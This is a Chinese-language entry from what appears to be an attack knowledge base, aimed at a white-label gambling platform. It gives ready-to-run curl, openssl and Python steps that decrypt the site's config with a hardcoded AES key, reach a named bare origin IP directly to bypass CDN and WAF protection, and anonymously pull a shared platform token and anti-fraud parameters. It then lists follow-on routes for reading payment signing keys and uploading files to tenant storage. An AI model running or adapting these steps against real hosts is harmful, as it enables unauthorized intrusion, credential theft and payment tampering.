# 裸源站直连暴露 WG-lobby /hall 配置面（siteCode 158）

## 1. 原理与适用面

WG-lobby 系白标赌场/资金盘由三类主机组成：

| 角色 | 特征 | 有无边缘 |
|---|---|---|
| 静态前端（会员大厅/代理台） | `/cocos/config_data.json` 为 base64(AES-128-ECB(thanks,pig4cloud)) 密文 | 可能有 CDN |
| 业务网关 `api_domain` | `/hall/api/**`，Go BFF，按 `siteCode` 头选租户 | 通常挂 CloudFront / volc-dcdn / 网宿 |
| **裸源站** | same `api_domain` 数组里的裸 IP，nginx 直出 | **无** |

`/cocos/config_data.json` 的 `api_domain[]` 同时列出 CDN 域名和裸 IP。裸 IP 公网 443 可达时，
`/hall/api/**` 完全可以不经边缘直接访问，且行为与 CDN 门面**逐字节一致**：

- 不存在的路由 → 两边都是 `404` / `36B` / `{"error_msg":"404 Route Not Found"}`
- `gohal/getSysInfo` → 两边都是 `200` / `~8340B` / 同一份 JSON

一致性本身就是判据：说明边缘没有做 WAF 挑战、路径改写、响应注入或 IP 白名单，
CDN 那一层的防护对"换成裸 IP 打"归零。同时说明拿到的是同一后端集群，不是蜜罐/影子站。

匿名可取的配置面内容（`getSysInfo`）：
- `data.token` —— **平台级公开 staticToken**，跨租户共享，是后续 `/hall/api` 信封（k1）的原料
- `geetest_captcha_id` / `fingerprintJS.publicKey` —— 风控参数，注册/登录绕过时要用
- `registermode`、`autoVisitorLogin`、`login_validate_mode`、各开关位 —— 决定后续走哪条注册通路

## 2. 前置条件

1. 目标静态前端/线路可读 `/cocos/config_data.json`（零凭据）；
2. 解出的 `api_domain[]` 里有**裸 IP**（不是所有租户都留裸 IP，有的只列 CDN 域名）；
3. 裸 IP 的 443 公网可达（TLS 可能直出，随机自签 → `curl -k`）；
4. 只要两个客户端可控头：`siteCode: <租户号>` + `currency: <该租户启用币种>`；
5. **不要走系统代理**：`curl --noproxy '*'`、`requests(trust_env=False)`。这是本族目标
   最常见的误判来源（代理页返回 200，或按 Host 二次分流造出假结果）。

## 3. 复现步骤

### 3.1 从静态线路解出 siteCode 与 api_domain

```bash
curl -sk --noproxy '*' --http1.1 \
  -o cfg.b64 -D cfg.hdr -w '[%{http_code} %{size_download}]\n' \
  'https://<STATIC_HOST>/cocos/config_data.json'
# 本例回显：[200 6444]
```

```python
import base64, json
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

raw = open('cfg.b64', 'rb').read().strip()
pt  = unpad(AES.new(b'thanks,pig4cloud', AES.MODE_ECB)
             .decrypt(base64.b64decode(raw)), 16)
d = json.loads(pt)
print('siteCode =', d['siteCode'])
print('api_domain =')
for x in d['api_domain']:
    print('  ', x)
```

openssl 等价：

```bash
openssl enc -d -aes-128-ecb -K $(printf 'thanks,pig4cloud' | xxd -p) \
  -base64 -A -in cfg.b64
```

期望：`siteCode` 为该租户号（本例 `"158"`），`api_domain[]` 里**同时**出现 CDN 门面域名
与裸 IP（本例 `https://153.43.87.217`），另有 `oss_domain[]` / `lobby_domain[]` /
`commonOssBucket` 等字段。

> 注意区分：`/cocos/config_data.json` 只存在于**静态前端/静态对象桶**上；
> 打到 `/hall/api` 网关只会得到 nginx 404。两条线路可能不同端口
> （本例静态线路是 `:63776`，业务源站是裸 `443`）。

### 3.2 裸源站直连，匿名取 getSysInfo

```bash
curl -sk --noproxy '*' --http1.1 -D - \
  -H 'siteCode: 158' -H 'currency: CNY' \
  'https://153.43.87.217/hall/api/gohal/getSysInfo?os_type=4&now=1'
```

期望回显（HTTP 200 / 8340B / `Server: nginx`）：

```json
{
  "code": 1,
  "msg": "返回成功",
  "data": {
    "token": "<REDACTED-STATIC_TOKEN>",
    "registermode": 3,
    "autoVisitorLogin": 1,
    "geetest_captcha_id": { "...": "..." },
    "fingerprintJS": { "publicKey": "..." },
    "...": "..."
  }
}
```

`data.token` 是平台级公开 staticToken。**不要把它写进脚本硬编码**——每次现场从
`getSysInfo` 取，它可能在平台侧轮换；同一值在多个租户间共享，这正是它被反复复用的原因。

### 3.3 404 oracle 对照，证明边缘防护被完全旁路

```bash
# 源站：不存在的路由
curl -sk --noproxy '*' --http1.1 -o /dev/null \
  -w 'origin %{http_code} %{size_download}\n' \
  -H 'siteCode: 158' -H 'currency: CNY' \
  'https://153.43.87.217/hall/api/zzz_not_exist_route'

# 同一租户的 CDN 门面：同一请求
curl -sk --noproxy '*' --http1.1 -o /dev/null \
  -w 'cdn    %{http_code} %{size_download}\n' \
  -H 'siteCode: 158' -H 'currency: CNY' \
  'https://<CDN_FACADE>/hall/api/zzz_not_exist_route'
```

期望：两边均 `404` / `36` 字节，body 逐字节相同：

```json
{"error_msg":"404 Route Not Found"}
```

再对 3.2 做同样对照（`getSysInfo`）：两边均 `200` / `8340B` / body 一致。
两处都一致 → 同一后端、无边缘改写、无 WAF 挑战；裸 IP 直连不受任何边缘白名单约束。

## 4. 判据表

| 现象 | 含义 |
|---|---|
| `/cocos/config_data.json` 200 + base64，AES-ECB 解出含裸 IP 的 api_domain | 拿到源站入口（前半程成立） |
| 裸 IP `getSysInfo` 200 + `code:1` + `data.token` | 匿名配置面成立，staticToken 到手 |
| 源站 vs CDN 的 404 oracle 均 404/36B **逐字节相同** | 边缘防护被旁路，且为同一后端（核心判据） |
| 源站 vs CDN 的 getSysInfo 均 200/8340B 相同 | 同一配置面，无边缘改写 |
| 源站返回不同 size、或有 `Via`/`X-Cache`/`cf-ray`/挑战页 | 该"源站"其实还在边缘后面，换 api_domain 里另一个 IP |
| 源站 410099 / 参数类错误码 | 进入业务层了，但 `currency` 不是该租户启用币种 |
| 只有 nginx 404 / 空响应 | 端口或 HOST 错；`/cocos/config_data.json` 不在 `/hall` 网关上 |
| 200 但 body 是 HTML/代理页 | 本机代理污染，加 `--noproxy '*'` |

## 5. 常见失败原因

1. **系统代理污染**（最高频）：代理页 200 / 0 字节超时 / 按 Host 假分流。
   `curl --noproxy '*' --http1.1`，python 用 `requests(trust_env=False)`。
2. **端口搞混**：静态线路与业务源站可能不同端口；`/hall/api` 打 63776 之类静态端口得不到 BFF。
3. **currency 填错**：必须是该租户启用币种（本族 CNY / USDT / PHP / VND），否则回
   410099 一类错误码，容易被误判成"接口不存在"。
4. **把 36B 的 404 当成后端挂了**：它是"路由不存在但网关活着"的探针，价值在**同构对照**，
   不是业务响应。真正判"接口存在"要看 200 + `code:1`。
5. **只解配置不落地**：解出 api_domain 后必须对裸 IP 实发一次 `getSysInfo`，
   拿到 `code:1` 才算复现；只交域名清单等于没验证。
6. **限速**：源站自身也有限速，保持 ≤2 req/s。

## 6. 后续利用面

拿到 staticToken + 裸源站通道后，把此前被边缘规则压制的路由改走裸 IP 重测：

```
POST /hall/api/member/register            注册主通路
POST /hall/api/member/getFastLogin        匿名访客共享 guest 会话
POST /hall/api/finance/payTypeV4          匿名读支付 signKey
POST /hall/api/finance/pay/payTypeSetting 匿名读平台支付配置
POST /hall/api/backstage/upload           匿名写入租户 OSS
```

要点：绕过的是**边缘**（WAF/CC/路径规则/IP 白名单），不是业务鉴权。
每条路由是否真的未授权，必须在 `/hall/api` 层单独验证并留回显。

## 7. 关联条目

- KB 798（waf）：`hall-bff-origin-direct-exposure-ningsu-cdn-bypass-sitecode32`
  —— 同族的"源站直连 vs 网宿 9110 一放一拦"差分；本条是"两边完全一致"，
  即根本没有边缘防护。
- KB 854 / 682 / 1308（info-leak）：`/cocos/config_data.json` 解密与全量基础设施枚举
  —— 本条补上"拿裸 IP 打进业务面"的后半程。
- KB 1112 / 788 / 563（auth-bypass）：staticToken 作为公开会话材料的具体利用面。